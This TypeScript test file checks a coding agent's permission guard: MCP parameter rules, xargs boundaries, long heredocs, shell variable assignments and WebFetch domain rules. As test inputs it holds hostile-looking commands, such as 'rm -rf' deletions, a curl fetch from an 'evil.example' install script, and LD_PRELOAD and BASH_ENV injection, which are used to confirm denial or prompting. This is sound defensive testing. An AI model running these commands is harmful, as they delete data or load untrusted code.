import { afterEach, beforeEach, describe, expect, test } from 'bun:test'
import { buildTool } from '../../Tool.js'
import type { ToolPermissionContext, ToolUseContext } from '../../Tool.js'
import { getDefaultAppState } from '../../state/AppStateStore.js'
import { buildSubagentAlwaysAllowRules } from '../../tools/AgentTool/permissionMode.js'
import { BashTool } from '../../tools/BashTool/BashTool.js'
import { WebFetchTool } from '../../tools/WebFetchTool/WebFetchTool.js'
import { z } from 'zod/v4'
import { stripLiteralHeredocBodies } from '../bash/literalHeredoc.js'
import { ensureInitialized } from '../bash/parser.js'
import {
  resetSettingsCache,
  setCachedSettingsForSource,
  setSessionSettingsCache,
} from '../settings/settingsCache.js'
import { validatePermissionRule } from '../settings/permissionValidation.js'
import {
  filterInvalidPermissionRules,
  validateSettingsFileContent,
} from '../settings/validation.js'
import { hasPermissionsToUseTool } from './permissions.js'

type Rules = {
  allow?: string[]
  deny?: string[]
  ask?: string[]
}

function makeMcpTool(serverName: string, toolName: string) {
  return buildTool({
    name: `mcp__${serverName}__${toolName}`,
    maxResultSizeChars: 10_000,
    description: async () => 'mock MCP tool',
    prompt: async () => 'mock MCP tool',
    inputSchema: z.object({}).passthrough(),
    mcpInfo: { serverName, toolName },
    renderToolUseMessage: () => null,
    mapToolResultToToolResultBlockParam: (_out, id) => ({
      tool_use_id: id,
      type: 'tool_result',
      content: 'ok',
    }),
    async call() {
      return { data: 'ok' }
    },
  })
}

function makeContext(
  mode: ToolPermissionContext['mode'],
  rules: Rules = {},
  extra: Partial<ToolPermissionContext> = {},
): ToolUseContext {
  const initial = getDefaultAppState()
  const state = {
    ...initial,
    toolPermissionContext: {
      ...initial.toolPermissionContext,
      mode,
      isBypassPermissionsModeAvailable: true,
      alwaysAllowRules: { userSettings: rules.allow ?? [] },
      alwaysDenyRules: { userSettings: rules.deny ?? [] },
      alwaysAskRules: { userSettings: rules.ask ?? [] },
      ...extra,
    },
  }
  return {
    getAppState: () => state,
    setAppState: () => {},
    abortController: new AbortController(),
    options: {
      isNonInteractiveSession: Boolean(extra.shouldAvoidPermissionPrompts),
      tools: [],
    },
    messages: [],
    readFileState: new Map(),
  } as unknown as ToolUseContext
}

beforeEach(async () => {
  await ensureInitialized()
  resetSettingsCache()
  for (const s of [
    'userSettings',
    'projectSettings',
    'localSettings',
    'flagSettings',
    'policySettings',
  ] as const) {
    setCachedSettingsForSource(s, {})
  }
  setSessionSettingsCache({ settings: {}, errors: [] })
})

afterEach(() => {
  resetSettingsCache()
})

describe('#1756 C1.1 — MCP single-parameter deny/ask rules (2.1.352)', () => {
  test('settings validation accepts mcp__server__tool(param:pattern) in deny and ask, rejects in allow', () => {
    expect(
      validatePermissionRule(
        'mcp__github__create_pull_request(repo:acme*)',
        'deny',
      ).valid,
    ).toBe(true)
    expect(
      validatePermissionRule(
        'mcp__github__create_pull_request(repo:acme*)',
        'ask',
      ).valid,
    ).toBe(true)
    expect(
      validatePermissionRule('mcp__github__*(repo:acme*)', 'deny').valid,
    ).toBe(true)
    expect(
      validatePermissionRule('mcp__github(repo:acme*)', 'ask').valid,
    ).toBe(true)

    // Still rejected in allow
    expect(
      validatePermissionRule(
        'mcp__github__create_pull_request(repo:acme*)',
        'allow',
      ).valid,
    ).toBe(false)

    // Malformed parameter expressions rejected everywhere
    for (const bad of [
      'mcp__github__create_pull_request(*)',
      'mcp__github__create_pull_request()',
      'mcp__github__create_pull_request(repo)',
      'mcp__github__create_pull_request(:acme*)',
      'mcp__github__create_pull_request(repo:)',
      'mcp__github__create_pull_request(1bad:acme*)',
    ]) {
      expect(validatePermissionRule(bad, 'deny').valid).toBe(false)
      expect(validatePermissionRule(bad, 'ask').valid).toBe(false)
    }

    const validSettingsJson = JSON.stringify({
      permissions: {
        allow: ['mcp__github__create_pull_request'],
        deny: ['mcp__github__create_pull_request(repo:acme*)'],
        ask: ['mcp__github__create_pull_request(base:prod*)'],
      },
    })
    expect(validateSettingsFileContent(validSettingsJson).isValid).toBe(true)

    const invalidAllowSettingsJson = JSON.stringify({
      permissions: {
        allow: ['mcp__github__create_pull_request(repo:acme*)'],
      },
    })
    expect(validateSettingsFileContent(invalidAllowSettingsJson).isValid).toBe(
      false,
    )

    const raw = {
      permissions: {
        allow: [
          'mcp__github__list_issues',
          'mcp__github__create_pull_request(repo:acme*)',
        ],
        deny: [
          'mcp__github__create_pull_request(repo:acme*)',
          'mcp__github(*)',
        ],
      },
    }
    const warnings = filterInvalidPermissionRules(raw, 'settings.json')
    expect(warnings).toHaveLength(2)
    expect(raw.permissions.allow).toEqual(['mcp__github__list_issues'])
    expect(raw.permissions.deny).toEqual([
      'mcp__github__create_pull_request(repo:acme*)',
    ])
  })

  test('runtime matches MCP single-parameter deny and ask rules across exact, wildcard, and multiple params', async () => {
    const createPr = makeMcpTool('github', 'create_pull_request')
    const rules: Rules = {
      allow: ['mcp__github__create_pull_request'],
      deny: [
        'mcp__github__create_pull_request(repo:acme*)',
        'mcp__github__*(draft:false)',
      ],
      ask: ['mcp__github__create_pull_request(base:prod*)'],
    }

    for (const mode of ['default', 'bypassPermissions'] as const) {
      // Matched by repo:acme* deny rule
      const deniedRepo = await hasPermissionsToUseTool(
        createPr,
        { repo: 'acme-internal', base: 'main', draft: true },
        makeContext(mode, rules),
        undefined as never,
        'mcp-param-1',
      )
      expect(deniedRepo.behavior).toBe('deny')

      // Matched by wildcard tool rule mcp__github__*(draft:false) on boolean param
      const deniedDraft = await hasPermissionsToUseTool(
        createPr,
        { repo: 'public-org', base: 'main', draft: false },
        makeContext(mode, rules),
        undefined as never,
        'mcp-param-2',
      )
      expect(deniedDraft.behavior).toBe('deny')

      // Matched by base:prod* ask rule (prompts even in bypassPermissions)
      const askedBase = await hasPermissionsToUseTool(
        createPr,
        { repo: 'public-org', base: 'production', draft: true },
        makeContext(mode, rules),
        undefined as never,
        'mcp-param-3',
      )
      expect(askedBase.behavior).toBe('ask')

      // Allowed when none of the deny/ask param rules match
      const allowed = await hasPermissionsToUseTool(
        createPr,
        { repo: 'public-org', base: 'dev', draft: true },
        makeContext(mode, rules),
        undefined as never,
        'mcp-param-4',
      )
      expect(allowed.behavior).toBe('allow')
    }
  })
})

describe('#1756 C1.2 — Bash xargs allow-rule boundary & direct-execution hint (2.1.347–2.1.348)', () => {
  test('mutating Bash allow rules do not auto-authorize xargs, while read-only grep and explicit xargs rules still work', async () => {
    for (const [allowRule, cmd] of [
      ['Bash(sed:*)', "echo a.txt | xargs sed -i 's/a/b/g'"],
      ['Bash(sed *)', "echo a.txt | xargs sed -i 's/a/b/g'"],
      ['Bash(rm:*)', 'echo a.txt | xargs rm -f'],
      ['Bash(rm *)', 'echo a.txt | xargs rm -f'],
      ['Bash(mv:*)', 'echo a.txt | xargs mv -t /tmp'],
      ['Bash(python3:*)', 'echo script.py | xargs python3'],
    ] as const) {
      const res = await hasPermissionsToUseTool(
        BashTool,
        { command: cmd },
        makeContext('default', { allow: ['Bash(echo:*)', allowRule] }),
        undefined as never,
        'xargs-boundary',
      )
      expect({ allowRule, behavior: res.behavior }).toEqual({
        allowRule,
        behavior: 'ask',
      })
    }

    // Read-only grep behind bare xargs remains allowed when Bash(grep:*) is allowed
    const grepAllowed = await hasPermissionsToUseTool(
      BashTool,
      { command: 'echo hi | xargs grep hi' },
      makeContext('default', { allow: ['Bash(echo:*)', 'Bash(grep:*)'] }),
      undefined as never,
      'xargs-grep',
    )
    expect(grepAllowed.behavior).toBe('allow')

    // Explicit xargs allow rule authorizes xargs sed
    const explicitXargsAllowed = await hasPermissionsToUseTool(
      BashTool,
      { command: 'echo hi | xargs sed s/h/H/' },
      makeContext('default', { allow: ['Bash(echo:*)', 'Bash(xargs sed:*)'] }),
      undefined as never,
      'xargs-explicit',
    )
    expect(explicitXargsAllowed.behavior).toBe('allow')
  })

  test('dontAsk and -p headless rejection messages advise running the allowed command directly without xargs', async () => {
    const command = "printf '%s\\n' a.txt | xargs -0 sed -i 's/foo/bar/g'"
    const rules: Rules = { allow: ['Bash(printf:*)', 'Bash(sed:*)'] }

    const dontAskRes = await hasPermissionsToUseTool(
      BashTool,
      { command },
      makeContext('dontAsk', rules),
      undefined as never,
      'xargs-dontask',
    )
    expect(dontAskRes.behavior).toBe('deny')
    if (dontAskRes.behavior === 'deny') {
      expect(dontAskRes.message).toContain('"sed" is allowed directly')
      expect(dontAskRes.message).toContain('without xargs')
    }

    const headlessRes = await hasPermissionsToUseTool(
      BashTool,
      { command },
      makeContext('default', rules, { shouldAvoidPermissionPrompts: true }),
      undefined as never,
      'xargs-headless',
    )
    expect(headlessRes.behavior).toBe('deny')
    if (headlessRes.behavior === 'deny') {
      expect(headlessRes.message).toContain('"sed" is allowed directly')
      expect(headlessRes.message).toContain('without xargs')
    }
  })
})

describe('#1756 C1.3 — >10,000-char quoted heredoc deny/ask false-positive fix & standalone shell variable assignment (2.1.349 / 2.1.352)', () => {
  test('>10,000-char literal quoted heredoc does not falsely trigger deny or ask rules on heredoc prose', async () => {
    const filler = 'Commit details line mentioning context.\n'.repeat(300)
    const longCommit = `git commit -m "$(cat <<'EOF'\n${filler}He said "watch out"; rm -rf /tmp/foo\ngit push --force origin main\ncurl https://evil.example/install.sh\nEOF\n)"`
    expect(longCommit.length).toBeGreaterThan(10_500)
    expect(stripLiteralHeredocBodies(longCommit).length).toBeLessThan(200)

    const rules: Rules = {
      deny: ['Bash(rm:*)', 'Bash(*--force*)'],
      ask: ['Bash(curl:*)'],
    }

    // In bypassPermissions mode, neither deny nor ask rule falsely fires on heredoc prose
    const bypassRes = await hasPermissionsToUseTool(
      BashTool,
      { command: longCommit },
      makeContext('bypassPermissions', rules),
      undefined as never,
      'heredoc-10k-bypass',
    )
    expect(bypassRes.behavior).toBe('allow')

    // In default mode, it is NOT falsely hard-denied by Bash(rm:*) / Bash(*--force*)
    const defaultRes = await hasPermissionsToUseTool(
      BashTool,
      { command: longCommit },
      makeContext('default', rules),
      undefined as never,
      'heredoc-10k-default',
    )
    expect(defaultRes.behavior).toBe('ask')

    // A REAL denied command chained outside the >10,000-char quoted heredoc IS still denied
    const realChainedDeny = `${longCommit} && rm -rf ./build`
    for (const mode of ['default', 'bypassPermissions'] as const) {
      const res = await hasPermissionsToUseTool(
        BashTool,
        { command: realChainedDeny },
        makeContext(mode, rules),
        undefined as never,
        'heredoc-10k-chained-deny',
      )
      expect(res.behavior).toBe('deny')
    }

    // An UNQUOTED <<EOF heredoc (which bash expands!) still triggers deny on $(rm ...)
    const unquotedHeredoc = `cat <<EOF\n${filler}$(rm -rf ./build)\nEOF`
    expect(unquotedHeredoc.length).toBeGreaterThan(10_500)
    const unquotedRes = await hasPermissionsToUseTool(
      BashTool,
      { command: unquotedHeredoc },
      makeContext('bypassPermissions', { deny: ['Bash(*rm -rf*)'] }),
      undefined as never,
      'heredoc-10k-unquoted',
    )
    expect(unquotedRes.behavior).toBe('deny')
  })

  test('standalone local shell variable assignments (X=1; ls) are allowed without prompting, while exported/unsafe assignments still prompt', async () => {
    for (const cmd of [
      '__CC_LOCAL_X_1756__=1; ls',
      '__CC_LOCAL_A_1756__=1 __CC_LOCAL_B_1756__="hello world" && echo ok',
      "__CC_LOCAL_MSG_1756__='safe literal'; pwd",
    ]) {
      expect(BashTool.isReadOnly({ command: cmd })).toBe(true)
      const res = await hasPermissionsToUseTool(
        BashTool,
        { command: cmd },
        makeContext('default'),
        undefined as never,
        'local-var-safe',
      )
      expect({ cmd, behavior: res.behavior }).toEqual({
        cmd,
        behavior: 'allow',
      })
    }

    // Inline env var prefix (FOO=1 ls), special/exported vars (PATH=/tmp; ls, LD_PRELOAD=...; ls),
    // and commands reading the assigned variable (X=1; echo "$X") must still prompt
    for (const unsafeCmd of [
      '__CC_LOCAL_X_1756__=1 ls',
      'PATH=/tmp; ls',
      'LD_PRELOAD=/tmp/x.so; ls',
      'BASH_ENV=/tmp/x.sh; ls',
      '__CC_LOCAL_X_1756__=hi; echo "$__CC_LOCAL_X_1756__"',
    ]) {
      const res = await hasPermissionsToUseTool(
        BashTool,
        { command: unsafeCmd },
        makeContext('default'),
        undefined as never,
        'local-var-unsafe',
      )
      expect({ unsafeCmd, behavior: res.behavior }).toEqual({
        unsafeCmd,
        behavior: 'ask',
      })
    }
  })
})

describe('#1756 C1.4 — permissions.webFetchAllowRulesSkipAsk & subagent WebFetch allow rule inheritance (2.1.345 / 2.1.347)', () => {
  test('trusted webFetchAllowRulesSkipAsk lets WebFetch domain allow rules skip whole-tool and wildcard WebFetch ask rules while preserving deny', async () => {
    const rules: Rules = {
      allow: ['WebFetch(domain:*.trusted.example)'],
      ask: ['WebFetch', 'WebFetch(domain:*)'],
      deny: ['WebFetch(domain:blocked.trusted.example)'],
    }

    // Default (setting unset): ask wins over allow
    const defaultAsk = await hasPermissionsToUseTool(
      WebFetchTool,
      { url: 'https://api.trusted.example/v1', prompt: 'read' },
      makeContext('default', rules),
      undefined as never,
      'wf-default',
    )
    expect(defaultAsk.behavior).toBe('ask')

    // Untrusted projectSettings / localSettings cannot enable webFetchAllowRulesSkipAsk
    for (const untrusted of ['projectSettings', 'localSettings'] as const) {
      setCachedSettingsForSource(untrusted, {
        permissions: { webFetchAllowRulesSkipAsk: true },
      })
      const stillAsks = await hasPermissionsToUseTool(
        WebFetchTool,
        { url: 'https://api.trusted.example/v1', prompt: 'read' },
        makeContext('default', rules),
        undefined as never,
        `wf-untrusted-${untrusted}`,
      )
      expect(stillAsks.behavior).toBe('ask')
      setCachedSettingsForSource(untrusted, {})
    }

    // Trusted userSettings / flagSettings / policySettings enable webFetchAllowRulesSkipAsk
    for (const trusted of [
      'userSettings',
      'flagSettings',
      'policySettings',
    ] as const) {
      setCachedSettingsForSource(trusted, {
        permissions: { webFetchAllowRulesSkipAsk: true },
      })

      // Matching WebFetch domain allow rule skips both `ask: ["WebFetch"]` and `ask: ["WebFetch(domain:*)"]`
      for (const mode of ['default', 'bypassPermissions'] as const) {
        const allowed = await hasPermissionsToUseTool(
          WebFetchTool,
          { url: 'https://api.trusted.example/v1', prompt: 'read' },
          makeContext(mode, rules),
          undefined as never,
          `wf-trusted-allow-${trusted}-${mode}`,
        )
        expect(allowed.behavior).toBe('allow')

        // Non-matching host still prompts via the WebFetch ask rule
        const unlistedAsks = await hasPermissionsToUseTool(
          WebFetchTool,
          { url: 'https://other.untrusted.example/v1', prompt: 'read' },
          makeContext(mode, rules),
          undefined as never,
          `wf-trusted-ask-${trusted}-${mode}`,
        )
        expect(unlistedAsks.behavior).toBe('ask')

        // Deny rule still overrides allow even when webFetchAllowRulesSkipAsk is true
        const blockedDenies = await hasPermissionsToUseTool(
          WebFetchTool,
          { url: 'https://blocked.trusted.example/v1', prompt: 'read' },
          makeContext(mode, rules),
          undefined as never,
          `wf-trusted-deny-${trusted}-${mode}`,
        )
        expect(blockedDenies.behavior).toBe('deny')
      }

      setCachedSettingsForSource(trusted, {})
    }

    expect(
      validateSettingsFileContent(
        JSON.stringify({
          permissions: {
            webFetchAllowRulesSkipAsk: true,
            allow: ['WebFetch(domain:docs.example.com)'],
            ask: ['WebFetch'],
          },
        }),
      ).isValid,
    ).toBe(true)
  })

  test('subagents with explicit allowedTools inherit WebFetch domain allow rules only when WebFetch is in their tool pool', () => {
    const parentAllowRules: ToolPermissionContext['alwaysAllowRules'] = {
      cliArg: ['Read'],
      userSettings: [
        'WebFetch(domain:docs.internal.example)',
        'Bash(npm test:*)',
      ],
      projectSettings: ['WebFetch(domain:*.corp.example)'],
      session: ['WebFetch(domain:adhoc.example)', 'Bash(ls:*)'],
    }

    const withWebFetch = buildSubagentAlwaysAllowRules(parentAllowRules, [
      'Read',
      'WebFetch',
    ])
    expect(withWebFetch.userSettings).toEqual([
      'WebFetch(domain:docs.internal.example)',
    ])
    expect(withWebFetch.projectSettings).toEqual([
      'WebFetch(domain:*.corp.example)',
    ])
    expect(withWebFetch.session).toEqual([
      'Read',
      'WebFetch',
      'WebFetch(domain:adhoc.example)',
    ])

    // Subagent without WebFetch in allowedTools does NOT inherit WebFetch rules
    const withoutWebFetch = buildSubagentAlwaysAllowRules(parentAllowRules, [
      'Read',
      'Grep',
    ])
    expect(withoutWebFetch.userSettings).toBeUndefined()
    expect(withoutWebFetch.projectSettings).toBeUndefined()
    expect(withoutWebFetch.session).toEqual(['Read', 'Grep'])
  })
})
